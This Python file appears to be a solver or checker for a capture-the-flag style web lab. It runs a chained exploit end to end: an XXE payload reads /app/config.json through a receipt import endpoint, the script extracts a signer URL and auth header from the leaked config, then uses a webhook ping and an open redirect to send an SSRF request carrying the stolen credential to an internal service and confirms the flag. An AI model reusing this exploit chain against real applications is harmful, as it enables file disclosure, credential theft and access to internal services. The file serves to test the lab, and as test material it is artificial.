import json
import os
import urllib.error
import urllib.parse
import urllib.request


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "xxe-ssrf.labs.localhost")

    xxe_payload = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE receipt [ <!ENTITY cfg SYSTEM "file:///app/config.json"> ]>'
        "<receipt><supplier>QA</supplier><amount>1</amount><notes>&cfg;</notes></receipt>"
    ).encode("utf-8")
    req1 = urllib.request.Request(
        f"{proxy_url}/api/receipts/import",
        data=xxe_payload,
        headers={"Host": lab_host, "Content-Type": "application/xml"},
        method="POST",
    )
    with urllib.request.urlopen(req1, timeout=5) as r1:
        parsed_note = json.loads(json.loads(r1.read().decode("utf-8"))["notes"])
        signer_url = parsed_note["signerEndpoint"]
        hdr_name = parsed_note["signerAuthHeader"]
        hdr_val = parsed_note["signerAuthValue"]

    redirect_target = f"http://portal:8080/api/redirect?to={urllib.parse.quote(signer_url, safe='')}"
    req2 = urllib.request.Request(
        f"{proxy_url}/api/webhooks/ping",
        data=json.dumps({"url": redirect_target, "headers": {hdr_name: hdr_val}}).encode("utf-8"),
        headers={"Host": lab_host, "Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req2, timeout=5) as r2:
        hook_res = json.loads(r2.read().decode("utf-8"))
        seal = json.loads(hook_res["body"])
        assert "EH{" in seal["seal"]


if __name__ == "__main__":
    verify()
